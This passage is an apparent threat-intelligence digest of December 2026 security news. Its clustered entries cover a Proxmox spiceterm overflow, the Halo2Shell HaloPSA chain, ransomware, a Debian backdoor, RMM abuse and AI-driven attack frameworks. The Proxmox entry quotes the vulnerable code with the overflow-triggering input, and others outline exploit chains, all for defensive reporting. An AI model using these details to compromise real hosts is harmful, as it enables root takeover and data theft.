NetScaler has updated integrated Web App Firewall signatures to help mitigate this CVE. Treat those signatures as a supporting control while installing the XenMobile fix. Record the patch result in the vulnerability management process and confirm it with the running version. Brandefense Blackhole counted 21 dark-chat posts mentioning CVE-2026-90436 from 30 September to 29 December 2026. Separately, a Brandefense GitHub search on 29 December 2026 counted seven public repositories naming the CVE. These are counts of mentions and named repositories, respectively; neither number measures XenMobile compromises. Frequently Asked
```

#### Corroborating sources (1)

- **Brandefense** (vendor_research_secondary)
  - Title: Citrix XenMobile Fixes Apache Axis CVE-2026-90436 Exposure
  - Published: 2026-12-29T00:49:07+00:00
  - Link: https://brandefense.io/security-news/citrix-xenmobile-cve-2026-90436-fix/
  - Summary: Citrix says XenMobile Server releases before 10.15 Rolling Patch 15 and 10.16 Rolling Patch 10 are affected. It reports exploitation on unmitigated instances and urges an update.

### Cluster 25f6cbe200 — score 13

- Title: Proxmox VE CVE-2026-157312: Console Flaw Lets Container Users Run Commands as Root on the Host
- Source: StepSecurity (software_supply_chain)
- Published: 2026-12-25T17:52:36+00:00
- Link: https://www.stepsecurity.io/blog/proxmox-cve-2026-157312-spiceterm-console-root
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-157312

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- cve_ids: CVE-2026-157312
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- threat_categories: active_exploitation
- cve_ids: CVE-2026-157312
- urgency_signals: actively_exploited
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
spiceterm 3.4.3 fixes a Proxmox VE console flaw that lets a user with access to one container run commands as root on the host. See what we reproduced, what the fix changes, and how to find, patch and hunt for it.
```

#### Full body

```
Back to Blog Threat Intel Proxmox VE CVE-2026-157312: Console Flaw Lets Container Users Run Commands as Root on the Host spiceterm 3.4.3 fixes a Proxmox VE console flaw that lets a user with access to one container run commands as root on the host. See what we reproduced, what the fix changes, and how to find, patch and hunt for it. Owais Shaikh View LinkedIn December 24, 2026 Share on X Share on X Share on LinkedIn Share on Facebook Follow our RSS feed Table of Contents Loading nav... On December 22, 2026, Proxmox released spiceterm 3.4.3 and vncterm 1.9.3 to fix five vulnerabilities in the programs behind the SPICE and noVNC consoles of Proxmox VE. This post covers CVE-2026-157312 , an integer overflow in spiceterm , the terminal emulator that the host starts for a SPICE console. spiceterm runs as root on the host. A user who can open the console of a single container can send it an oversized screen size, corrupt its memory, and run commands as root on the host. John Jean of Wargan found the flaw and reported it to Proxmox on December 17. The advisory describes running a command as root on two Proxmox VE 9.3 hosts, from an account limited to the console of one container. The researcher has not published the exploit. We compiled the spiceterm source from before and after the fix, reproduced the memory corruption, and confirmed that the fix stops it. We did not attempt code execution. At a glance CVE: CVE-2026-157312, one of five fixed by Proxmox advisory PSA-2026-00144-1 Severity: CVSS 3.1 9.9, Critical (CVSS 4.0: 9.4, Critical). Both scores come from VulnCheck, which assigned the CVE. Proxmox's advisory gives no score. Component: spiceterm , which serves the SPICE console of containers and of the node shell Impact: code execution as root on the Proxmox VE host, from an account that can open one container's console Affected: spiceterm before 3.4.3 Fixed: spiceterm 3.4.3, for Proxmox VE 9. Proxmox VE 8 reached end of support in August 2026, and we found no fixed package for it in the pve-no-subscription repository as of December 24, 2026. What the attacker needs: an account with VM.Console on a container, a shell in that container, and network access to the Proxmox VE API (port 8006) and the SPICE proxy (port 3128) Exploited in the wild: We found no reports as of December 25, 2026. CVE-2026-157312 is not in CISA's Known Exploited Vulnerabilities catalog. How the Bug Works Containers and the node shell have no graphical screen. When a user opens one of them over SPICE, the host starts spiceterm to draw the terminal, with one root process per console. The attack path. Steps 2 and 3 are the ones that corrupt memory in spiceterm . View full size . A SPICE client tells the server how large its window is with a VD_AGENT_MONITORS_CONFIG message. spiceterm passes the width and height from that message to spiceterm_resize() without checking them. That function rounds the values and hands them to two places: void spiceterm_resize(spiceTerm *vt, uint32_t width, uint32_t height) { width = (width / 8) * 8; height = (height / 16) * 16; ... spice_screen_resize(vt->screen, width, height); init_spiceterm(vt, width, height); The screen code limits the size to 2560 by 1440 pixels. The terminal code, init_spiceterm() , does not. It converts pixels to character cells, keeps 20 screens of scrollback, and allocates a buffer for all of it: vt->width = width / 8; vt->height = height / 16; vt->total_height = vt->height * 20; ... vt->cells = (TextCell *)calloc(sizeof(TextCell), vt->width * vt->total_height); vt->width and vt->total_height are 32-bit integers, so a large enough size makes their product wrap around. The advisory's example is 563714472 by 1024 pixels: The terminal becomes 70,464,309 columns wide and 1,280 lines long. That is 90,194,315,520 cells, a number that needs 37 bits. Cut to 32 bits, it becomes 2,304. calloc() allocates 2,304 cells, but the terminal still believes it has 70 million columns. Every later bounds check compares against
```

#### Corroborating sources (1)

- **StepSecurity** (software_supply_chain)
  - Title: Proxmox VE CVE-2026-157312: Console Flaw Lets Container Users Run Commands as Root on the Host
  - Published: 2026-12-25T17:52:36+00:00
  - Link: https://www.stepsecurity.io/blog/proxmox-cve-2026-157312-spiceterm-console-root
  - Summary: spiceterm 3.4.3 fixes a Proxmox VE console flaw that lets a user with access to one container run commands as root on the host. See what we reproduced, what the fix changes, and how to find, patch and hunt for it.

### Cluster 8d4d480155 — score 12

- Title: n0n Ransomware
- Source: Intel 471 (ransomware_ecrime_financial_crime)
- Published: 2026-12-23T17:15:42+00:00
- Link: https://www.intel471.com/blog/emerging-threat-n0n-ransomware
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: apt_espionage, ransomware_extortion, supply_chain
- affected_industries: financial_services, healthcare, manufacturing_industrial, telecommunications
- urgency_signals: preauth_unauth
- content_type: news_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- threat_categories: ransomware_extortion, supply_chain, apt_espionage
- affected_industries: healthcare, financial_services, manufacturing_industrial, telecommunications
- urgency_signals: preauth_unauth
- content_type: news_report
- confidence_tier: tier_2_operator

#### Summary

```
n0n Ransomware is a financially motivated ransomware and data extortion operation that first emerged in September 2026. It primarily relies on compromised credentials, cloud infrastructure abuse, and third-party supply chain compromises to facilitate data theft and extortion.
```

#### Full body

```
n0n Ransomware Dec 23, 2026 Threat Overview - n0n Ransomware n0n Ransomware is a financially motivated ransomware and data extortion operation that first emerged in September 2026, targeting organizations across North America, South America, Europe, and Asia, including the United States, Canada, South Korea, Germany, Brazil, and the United Kingdom. The group's reported targeting spans financial services, maritime shipping, logistics, telecommunications, healthcare, manufacturing, technology, and retail. Unlike traditional ransomware operations, n0n primarily relies on compromised credentials, cloud infrastructure abuse, and third-party supply chain compromises to facilitate data theft and extortion. Furthermore, the group frequently prioritizes data theft and destruction over conventional file encryption, and the compromise of analytics provider Qubole exposed customer information associated with JPMorgan Chase, Visa, and Mastercard. Download the Emerging Threat Report Related Articles Emerging Threats // Dec 17, 2026 ARTEX Update Six new Azure-focused hunts, developed through the analysis of observed ARTEX activity, have been added, and three hunts have been newly tagged to ARTEX. Emerging Threats // Dec 17, 2026 NemesIIS NemesIIS is a critical unauthenticated remote code execution vulnerability affecting Microsoft ASP.NET on .NET Framework running under Internet Information Services (IIS), publicly disclosed on December 8, 2026, with a CVSS score of 9.8. The vulnerability stems from improper handling of attacker-controlled input within the ASP.NET dynamic compilation pipeline, allowing malicious actors to execute arbitrary code through a specially crafted HTTP request without authentication or user interaction. Emerging Threats // Nov 16, 2026 ARTEX ARTEX is an open-source, AI-driven offensive framework originally observed in July 2026 that has been increasingly weaponized by financially motivated and espionage-oriented threat actors.
```

#### Corroborating sources (1)

- **Intel 471** (ransomware_ecrime_financial_crime)
  - Title: n0n Ransomware
  - Published: 2026-12-23T17:15:42+00:00
  - Link: https://www.intel471.com/blog/emerging-threat-n0n-ransomware
  - Summary: n0n Ransomware is a financially motivated ransomware and data extortion operation that first emerged in September 2026. It primarily relies on compromised credentials, cloud infrastructure abuse, and third-party supply chain compromises to facilitate data theft and extortion.

### Cluster 533b59a821 — score 12

- Title: Backdoor in Debian Linux
- Source: Schneier on Security (practitioner_analysis)
- Published: 2026-12-28T12:03:41+00:00
- Link: https://www.schneier.com/blog/archives/2026/12/backdoor-in-debian-linux.html
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: web_shell_backdoor
- content_type: threat_research
- confidence_tier: tier_3_analysis

#### Primary article taxonomy
- threat_categories: web_shell_backdoor
- content_type: threat_research
- confidence_tier: tier_3_analysis

#### Summary

```
Google just discovered a backdoor in Debian Linux: During an audit of Debian packages, we discovered a backdoor in anacron affecting versions 2.3-46 through 2.3-53. This backdoor allows an attacker to run a 4KB payload matching a specific sha256 hash as root. The specific payload is unknown, but presumably is a stager that runs additional code. This backdoor was added in https://salsa.debian.org/debian/anacron/-/commit/2ae4c0027845700e4ac8a9031c1804a0b318c8eb to fix https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1120956 , a bug reported by the author of the commit. The bug fix adds support for checking the hashes of anacron files, but hides a backdoor in the new code...
```

#### Full body

```
Clive Robinson • December 28, 2026 7:13 PM @ Bruce, ALL, With regards, “One of my hopes for automatic AI vulnerability finding is that it will become a lot harder to slip backdoors into software.” That’s the wrong “New Year Wish” to solve the actual real problem of, “Vulnerable systems reachable by attackers.” As I’ve indicated before a question to ask is, “Why does this computer have external connectivity?” And mostly the answer is actually, “No real reason!” Now consider the issue that Consumer and Commercial OS’s now have many more lines of code than any one human can read let alone fully understand. The economic cost of using Current AI LLM and ML Systems is to be honest “excessive for the benefit. Further there is the issue of, “Known Instances and Known Classes” Of vulnerabilities, if they were not in the ML training data, then they won’t be in the LLM weights then the probability that a “New Instance” of vulnerability is found is quite low and if in a “New Class” even lower still. I could go through why yet again but it will still be as dull a read.
```

#### Corroborating sources (1)

- **Schneier on Security** (practitioner_analysis)
  - Title: Backdoor in Debian Linux
  - Published: 2026-12-28T12:03:41+00:00
  - Link: https://www.schneier.com/blog/archives/2026/12/backdoor-in-debian-linux.html
  - Summary: Google just discovered a backdoor in Debian Linux: During an audit of Debian packages, we discovered a backdoor in anacron affecting versions 2.3-46 through 2.3-53. This backdoor allows an attacker to run a 4KB payload matching a specific sha256 hash as root. The specific payload is unknown, but presumably is a stager that runs additional code. This backdoor was added in https://salsa.debian.org/debian/anacron/-/commit/2ae4c0027845700e4ac8a9031c1804a0b318c8eb to fix https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1120956 , a bug reported by the author of the commit. The bug fix adds support for checking the hashes of anacron files, but hides a backdoor in the new code...

### Cluster e90ffbb007 — score 12

- Title: Red Cell Alert: Halo2Shell
- Source: WatchGuard - Secplicity (vendor_research_secondary)
- Published: 2026-12-28T18:03:10+00:00
- Link: https://www.watchguard.com/wgrd-red-cell/blog/red-cell-alert-halo2shell
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation, zero_day
- affected_products: GitHub, Microsoft 365, Microsoft Windows
- urgency_signals: actively_exploited, critical_cvss, no_patch_yet, poc_available, zero_day
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- threat_categories: zero_day, active_exploitation
- affected_products: Microsoft 365, GitHub, Microsoft Windows
- urgency_signals: actively_exploited, zero_day, no_patch_yet, poc_available, critical_cvss
- content_type: news_report
- confidence_tier: tier_5_chatter

#### Summary

```
Summary Severity: Critical (researcher-rated CVSS 9.8; no CVE assigned). Public proof-of-concept code is released. Halo reported at 15:58 UTC on December 28 that exploitation has now been observed in some unpatched self-hosted instances. Action: If you self-host HaloPSA, treat the server as exposed. Take it off the internet, preserve evidence, install Halo’s fixed build (stable 2.250.115 or beta 2.264.9, per Huntress), then hunt for compromise. If Halo hosts your instance, Halo says it is patched and back online. On December 27, a researcher who goes by MSPNightmare (Sean Bales) published a
```

#### Full body

```
The Red Cell Blog Cybersecurity Headlines & Trends Explained Go to Summary Severity: Critical (researcher-rated CVSS 9.8; no CVE assigned). Public proof-of-concept code is released. Halo reported at 15:58 UTC on December 28 that exploitation has now been observed in some unpatched self-hosted instances. Action: If you self-host HaloPSA, treat the server as exposed. Take it off the internet, preserve evidence, install Halo’s fixed build (stable 2.250.115 or beta 2.264.9, per Huntress), then hunt for compromise. If Halo hosts your instance, Halo says it is patched and back online. On December 27, a researcher who goes by MSPNightmare (Sean Bales) published a working, no-login exploit chain for HaloPSA, which he named Halo2Shell. It starts with one anonymous web request to the ticket API and ends with remote code execution as SYSTEM on the Windows server. Halo’s own incident log calls it a zero-day. Within about two hours, Halo took every hosted instance worldwide offline as a precaution. It restored them, patched, at 06:25 UTC on December 28. This matters well beyond Halo’s customers. A PSA holds client documentation, integration credentials, and API keys for RMM, Microsoft 365, and more. One compromised PSA can hand an attacker a path into every client an MSP manages. Take three steps today: Self-hosted: take the server offline now, as Halo strongly recommends. If you truly can’t, block POST requests to /api/tickets and /api/kbarticle/vote at a WAF. Don’t treat the WAF as a fix. Before you patch or reboot: snapshot the server and copy the IIS logs. The exploit deletes its own staged files. Then: install Halo’s fixed build, check for the indicators below, and rotate every credential stored in HaloPSA if you find anything. This is a developing issue. As we learn more about exploitation in the wild, additional Halo information or version details, or IoC/IoAs, we may update this post with those additional details. Timeline All times are UTC. Halo entries come from its status-page incident log as of 15:58 UTC on December 28. The incident is titled “Zero day vulnerability found in the /api/tickets endpoint.” When (UTC) Source What was new Dec 27, ~20:35 Sean Bales, GitHub (MSPNightmare) and X post Full disclosure and working PoC published. The X post summarizes the chain: anonymous POST to the ticket API, SQL as the app-pool DB login, temporary admin API key, HTML-to-image tool abuse, SYSTEM. Rated 9.8 against HaloPSA 2.250.112. Dec 27, ~21:00 r/msp PSA post First MSP warning, written at 4 PM ET before any Halo statement. Self-hosters told to go VPN-only, snapshot the server and copy IIS logs, and audit API applications. Untested by the poster. Dec 27, 21:39 Halo status page Incident opened (investigating). Firewall rules applied across the hosted platform; ticket access briefly unavailable 21:04 to 21:10; Slack ticket creation unavailable. Two on-prem WAF rules published: block POST to /api/tickets and POST to /api/kbarticle/vote. No WAF: take the instance down until a fixed version is public. Dec 27, later r/msp, Halo rep u/halotim (edit to the PSA post; also cited by Huntress ) Hosted clients protected by WAF rules. On-prem customers should take instances down until further notice. Dec 27, 22:06 Halo status page Permanent fix built, tested and rolling out on the hosted platform. Firewall rules stay in place until it finishes. Dec 27, 22:19 Halo status page Second endpoint with the same vulnerability found. Another build started. Endpoint and WAF rules updated. Dec 27, 22:37 Halo status page All instances taken offline as a precaution (UK, EU, Canada, US, APAC, South Africa). WAF logs reviewed repeatedly; no evidence of breach. Dec 27, 22:56 Sean Bales (as referenced by Halo) Further findings published about potential additional vulnerabilities. Dec 27, 23:38 Halo status page New findings not yet validated. Instances stay offline. Dec 28, 00:03 Halo status page Original vulnerability patched and fix validated. Instances stay offlin
```

#### Corroborating sources (1)

- **WatchGuard - Secplicity** (vendor_research_secondary)
  - Title: Red Cell Alert: Halo2Shell
  - Published: 2026-12-28T18:03:10+00:00
  - Link: https://www.watchguard.com/wgrd-red-cell/blog/red-cell-alert-halo2shell
  - Summary: Summary Severity: Critical (researcher-rated CVSS 9.8; no CVE assigned). Public proof-of-concept code is released. Halo reported at 15:58 UTC on December 28 that exploitation has now been observed in some unpatched self-hosted instances. Action: If you self-host HaloPSA, treat the server as exposed. Take it off the internet, preserve evidence, install Halo’s fixed build (stable 2.250.115 or beta 2.264.9, per Huntress), then hunt for compromise. If Halo hosts your instance, Halo says it is patched and back online. On December 27, a researcher who goes by MSPNightmare (Sean Bales) published a

### Cluster dbc68855af — score 11

- Title: Abuse With RMMs: The Needle in a Haystack
- Source: Unit 42 (threat_research_primary)
- Published: 2026-12-28T15:00:14+00:00
- Link: https://unit42.paloaltonetworks.com/rmm-abuse-threat-hunting/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: ScreenConnect

#### Cluster taxonomy (union across members)
- threat_categories: apt_espionage
- affected_industries: government
- affected_products: Palo Alto Networks, ScreenConnect
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: apt_espionage
- affected_industries: government
- affected_products: ScreenConnect, Palo Alto Networks
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
Discover how attackers exploit legitimate RMM tools like ScreenConnect and AnyDesk to deploy malware, and how defenders can hunt malicious RMM abuse. The post Abuse With RMMs: The Needle in a Haystack appeared first on Unit 42 .
```

#### Full body

```
Threat Research Center Threat Research Malware Malware Abuse With RMMs: The Needle in a Haystack 21 min read Related Products Advanced DNS Security Advanced IP Defense Advanced URL Filtering Advanced WildFire Cloud-Delivered Security Services Cortex Cortex Agentic Endpoint Security Cortex XDR Cortex XSIAM Idira Prisma Browser Prisma SASE Unit 42 Incident Response Unit 42 Threat Intelligence Services By: Rem Dudas Sun Obziler Published: December 28, 2026 Categories: Malware Threat Research Tags: Cryptominers Cyber espionage DLL Sideloading Lure PowerShell Share Executive Summary Across campaigns ranging from financially motivated cybercrime to espionage, we have observed attackers deploying remote monitoring and management (RMM) clients to obtain the same control as a remote access Trojan (RAT). An RMM tool is legitimate for authorized use. It is signed by a reputable vendor, its traffic is typically allowed by organizations, and it behaves the same way whether operated by an IT team or an attacker. This makes abuse with RMMs difficult to detect in practice, but a consistent analytical method we have developed allows defenders to tell the two apart. To demonstrate our analytical framework in practice, we examined two intrusion sets from our 2026 telemetry that exemplify how different attackers exploit RMM tools. First, we investigated an active, financially motivated campaign, tracked as CL-CRI-1313. The attackers behind this cluster of activity distribute trojanized downloads of popular software that silently install a rogue RMM client. The attackers used a rogue RMM client to deploy Digger, a previously unknown RAT that manages cryptominers and steals credentials. In a second intrusion, we identified an activity cluster tracked as CL-UNK-1332 where attackers compromised a government web server in Southeast Asia and installed an RMM client as a fallback channel into the network. Distinguishing legitimate use from misuse depends entirely on operational circumstances. Individual RMM artifacts are rarely malicious in isolation, so we evaluated both intrusions against a four-layer hunting model, focusing on context, delivery, hiding and impact. We provide practical hunting guidance for each layer, describing the artifacts that indicate misuse rather than routine administration. In both of these cases, we found no evidence of a new vulnerability or weakness in the various legitimate RMM products detailed in this article. Palo Alto Networks customers are better protected from the threats discussed above through the following products and services: Advanced WildFire Advanced URL Filtering , Advanced DNS Security and Advanced IP Defense Prisma Browser Cortex Agentic Endpoint Security Cortex XDR and XSIAM Idira Endpoint Privilege Manager (EPM) Idira Privileged Access Management (PAM) Idira Secrets Manager Unit 42 Threat Intel Services are designed to provide organizations with tailored intelligence and direct access to our analysts to help assess relevant threats, prioritize risks and determine appropriate actions. If you think you might have been compromised or have an urgent matter, contact the Unit 42 Incident Response team . Related Unit 42 Topics Remote Access Tools (RATs) , Cybercrime, RMM Abuse Abuse with RMMs — A Guide for the Uninitiated RMM tools, such as AnyDesk and ScreenConnect, allow administrators to monitor and operate computers remotely. Most of these products share a common design. A lightweight client runs on the managed endpoint, usually as a service so that it starts with each system restart. The client connects to a remote server, and the administrator reaches the endpoint through that relay. This architecture is intentional for legitimate administrative workflows. It allows any help desk technician to reach a laptop on a home network. However, for an attacker, the same design solves several operational challenges at once. Attackers need a method to run commands and move files, a way to return after a reboot or a
```

#### Corroborating sources (1)

- **Unit 42** (threat_research_primary)
  - Title: Abuse With RMMs: The Needle in a Haystack
  - Published: 2026-12-28T15:00:14+00:00
  - Link: https://unit42.paloaltonetworks.com/rmm-abuse-threat-hunting/
  - Summary: Discover how attackers exploit legitimate RMM tools like ScreenConnect and AnyDesk to deploy malware, and how defenders can hunt malicious RMM abuse. The post Abuse With RMMs: The Needle in a Haystack appeared first on Unit 42 .

### Cluster 050ed25cc0 — score 11

- Title: 28th December– Threat Intelligence Report
- Source: Check Point Research (threat_research_primary)
- Published: 2026-12-28T14:50:18+00:00
- Link: https://research.checkpoint.com/2026/28th-december-threat-intelligence-report-2/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- affected_industries: aviation_defense, financial_services, government, healthcare
- affected_products: Ivanti
- cve_ids: CVE-2026-121278, CVE-2026-125351, CVE-2026-145459, CVE-2026-149407
- urgency_signals: actively_exploited, critical_cvss, preauth_unauth
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: active_exploitation
- affected_industries: healthcare, financial_services, government, aviation_defense
- affected_products: Ivanti
- cve_ids: CVE-2026-125351, CVE-2026-145459, CVE-2026-121278, CVE-2026-149407
- urgency_signals: actively_exploited, preauth_unauth, critical_cvss
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
For the latest discoveries in cyber research for the week of 28th December, please download our Threat Intelligence Bulletin. TOP ATTACKS AND BREACHES Cryptocurrency exchange Coinbase confirmed that attackers exploited a platform bug to steal corporate funds. The theft was estimated at $85.6 million across 40 wallets. Coinbase did not confirm that figure but said […] The post 28th December– Threat Intelligence Report appeared first on Check Point Research .
```

#### Full body

```
FILTER BY YEAR 2026 2025 2024 2023 2022 2021 2020 2019 2018 2017 2016 28th December– Threat Intelligence Report December 28, 2026 https://research.checkpoint.com/2026/28th-december-threat-intelligence-report-2/ For the latest discoveries in cyber research for the week of 28th December, please download our Threat Intelligence Bulletin . TOP ATTACKS AND BREACHES Cryptocurrency exchange Coinbase confirmed that attackers exploited a platform bug to steal corporate funds. The theft was estimated at $85.6 million across 40 wallets. Coinbase did not confirm that figure but said it had patched the flaw and that customer accounts and funds were unaffected. Japan’s Digital Agency disclosed a breach affecting two application systems connected to Mynaportal, Japan’s online government services portal. The incident potentially exposed personal information belonging to approximately 300,000 individuals, including national identification numbers for 9,000 people and bank account numbers for 11,000 others. American healthcare provider Orlando Health disclosed a cyberattack involving the AI-powered hacking tool ARTEX, prompting the organization to take several IT systems offline. The incident disrupted electronic systems and telephone services across its hospital network, forcing medical personnel to adopt alternative procedures while recovery efforts continued. Ivanti suspended all cloud environments for its IT Service Management platform after attackers used the ARTEX AI tool to abuse legitimate platform functions. Hundreds of customers reported attempted exploitation. Ivanti advised commercial customers to treat credentials they had shared with the company as compromised. AI THREATS Researchers identified AI agents targeting more than 130 defense, aerospace and research organizations in the US and Europe. Records on exposed servers showed agents selecting targets and testing vulnerabilities under human supervision. The researchers also reported that attackers gained administrative access to 138 Artifactory servers. Researchers analyzed conversations and files from publicly accessible attacker-controlled servers. In one case, they estimated that a CyberStrikeAI operation targeting 25 hostnames belonging to financial institutions incurred about $30 in AI model costs over five days. In a separate ARTEX case, a recovered task summary indicated that attackers exported approximately 19.25 million database records in nine minutes from what researchers believe was a single financial institution. PaperCut warned that attackers are using AI to develop and execute multistage attacks against publicly accessible PaperCut NG and MF print servers. The company urged customers to disconnect exposed servers and check for signs of compromise ahead of security updates scheduled for December 29. VULNERABILITIES AND PATCHES IBM disclosed CVE-2026-125351 (CVSS 9.8), a critical vulnerability affecting its Security Verify Access and Verify Identity Access enterprise authentication platforms. The flaw allows unauthenticated remote attackers to execute arbitrary system commands. IBM released versions 10.0.9.5 and 11.0.4 to address the vulnerability. Apple patched CVE-2026-145459 (CVSS 7.0), a MobileBackup vulnerability affecting iPhones and iPads that could allow arbitrary code execution through malicious SQLite databases. The flaw may have been exploited in sophisticated attacks against specific individuals. Apple released iOS 27.3.1 and iPadOS 27.3.1 to address the vulnerability. Adobe released security updates addressing CVE-2026-121278 (CVSS 9.9), a critical path traversal vulnerability affecting Adobe Experience Manager 6.5 and 6.5 LTS. The flaw could allow authenticated attackers with limited privileges to execute arbitrary code. Adobe reported no evidence of exploitation in the wild. The Apache Software Foundation disclosed CVE-2026-149407, a remote code execution vulnerability in its Syncope identity management platform. Attackers exploited the flaw through a
```

#### Corroborating sources (1)

- **Check Point Research** (threat_research_primary)
  - Title: 28th December– Threat Intelligence Report
  - Published: 2026-12-28T14:50:18+00:00
  - Link: https://research.checkpoint.com/2026/28th-december-threat-intelligence-report-2/
  - Summary: For the latest discoveries in cyber research for the week of 28th December, please download our Threat Intelligence Bulletin. TOP ATTACKS AND BREACHES Cryptocurrency exchange Coinbase confirmed that attackers exploited a platform bug to steal corporate funds. The theft was estimated at $85.6 million across 40 wallets. Coinbase did not confirm that figure but said […] The post 28th December– Threat Intelligence Report appeared first on Check Point Research .

### Cluster 27a269f369 — score 11

- Title: 2026: The year cybercriminals hired an AI workforce
- Source: Malwarebytes Blog (threat_research_primary)
- Published: 2026-12-28T11:46:11+00:00
- Link: https://www.malwarebytes.com/blog/ai/2026/12/2026-the-year-cybercriminals-hired-an-ai-workforce
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: apt_espionage, credential_theft, phishing_social_eng, supply_chain
- affected_industries: financial_services
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: supply_chain, phishing_social_eng, credential_theft, apt_espionage
- affected_industries: financial_services
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
AI agents can now carry out complex cyberattacks with little human help. Here's how the new speed and scale of attacks will impact you.
```

#### Full body

```
AI , Data breaches , Scams 2026: The year cybercriminals hired an AI workforce by Pieter Arntz | December 28, 2026 In this article Cybercriminals are using AI to carry out complex cyberattacks with little human intervention AI can find and exploit overlooked security weaknesses at unprecedented speed and scale Stolen customer data could fuel more convincing scams, fraud, and attempts to break into your online accounts For years, security experts have warned that AI would change cybercrime. In 2026, those changes came faster and had a bigger effect than many of us expected. Attackers are now using AI to carry out cyberattacks themselves, rather than simply to write more convincing phishing emails. On December 16, CERT-EU, the cybersecurity service for EU institutions, said that since October it has been responding to a growing number of incidents in which attackers used AI to drive the attack. It called this a fundamental shift. AI is carrying out much of the hacking operation, with human operators likely overseeing the process. Consumers may never see one of these attacks taking place. But the data stolen in these attacks could fuel the next scam email you receive, the next fraudulent phone call, or the next attempt to break into your bank account. Here’s what changed and what it means for you. The techniques aren’t new, but the speed is The attacks aren’t magic. CERT-EU says the techniques aren’t new, but the speed and scale are. The way in is usually mundane: a default password, a forgotten internet-facing application, an unused account that still works, or an access token left where it shouldn’t be. What this means is that no weakness is too small, obscure, or tedious for it to be found and tried. These tools can chain several low-severity problems into one serious breach. The tools are called agentic offensive frameworks. Given a target and an objective, they can plan the attack, assess their progress, and adapt when one route fails. Names include ARTEX, CyberStrikeAI, Cairn, PentAGI, and HexStrike. The original ARTEX code repository was taken down in October, but copies and modified versions remain freely available. That makes the use of such powerful tools no longer limited to state-sponsored attackers. Capabilities that once required a highly skilled team are now accessible to a much wider range of attackers, including cybercriminals motivated purely by financial gain. When an AI agent breaks into a company, it doesn’t stop at one server. CERT-EU describes the tools stealing passwords, keys, and tokens, reusing them across systems, and planting backdoors to regain access later. The supply chain is a particular worry. Suppliers, contractors, and IT service providers with access to a company’s systems can also provide a way in for attackers. CERT-EU expects AI-driven supply chain attacks to increase. How this affects consumers For you, the fallout may be familiar, but the speed and scale of these attacks are cause for concern: Stolen customer data , such as names, email addresses, phone numbers, and order histories, from retailers, airlines, or other service providers. Targeted scams built using that stolen data. A message that quotes your real order number, your real account manager, or your recent purchase is much more convincing. Credential stuffing , where attackers try stolen usernames and passwords on your other accounts. Supply chain attacks can also make it harder to know whether your personal information has been compromised. A single attack can span multiple devices, accounts, cloud services, and code repositories, making it difficult for a company to establish the full extent of the breach. It may take time for a company to determine what was taken, so you may not hear immediately. And you may receive a breach notification from a company you’ve never heard of, let alone knew they had your personal information. CERT-EU expects AI-driven attacks to keep increasing in the coming weeks and says reduced staffing and
```

#### Corroborating sources (1)

- **Malwarebytes Blog** (threat_research_primary)
  - Title: 2026: The year cybercriminals hired an AI workforce
  - Published: 2026-12-28T11:46:11+00:00
  - Link: https://www.malwarebytes.com/blog/ai/2026/12/2026-the-year-cybercriminals-hired-an-ai-workforce
  - Summary: AI agents can now carry out complex cyberattacks with little human help. Here's how the new speed and scale of attacks will impact you.

### Cluster d2ca49aa7e — score 11

- Title: Public "Halo2Shell" Exploit Gives Unauthenticated Attackers SYSTEM Access on HaloPSA Servers
- Source: Huntress (detection_response_operations)
- Published: 2026-12-28T00:00:00+00:00
- Link: https://www.huntress.com/blog/halo2shell-halopsa
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: (none)

#### Cluster taxonomy (union across members)
- threat_categories: zero_day
- affected_products: GitHub
- urgency_signals: poc_available, preauth_unauth, zero_day
- content_type: news_report
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- threat_categories: zero_day
- affected_products: GitHub
- urgency_signals: zero_day, preauth_unauth, poc_available
- content_type: news_report
- confidence_tier: tier_2_operator

#### Summary

```
Public exploit code lets an unauthenticated attacker take full control of a self-hosted HaloPSA server, then use the credentials it stores to reach the MSP's clients. On-premises customers should take HaloPSA offline now.
```

#### Full body

```
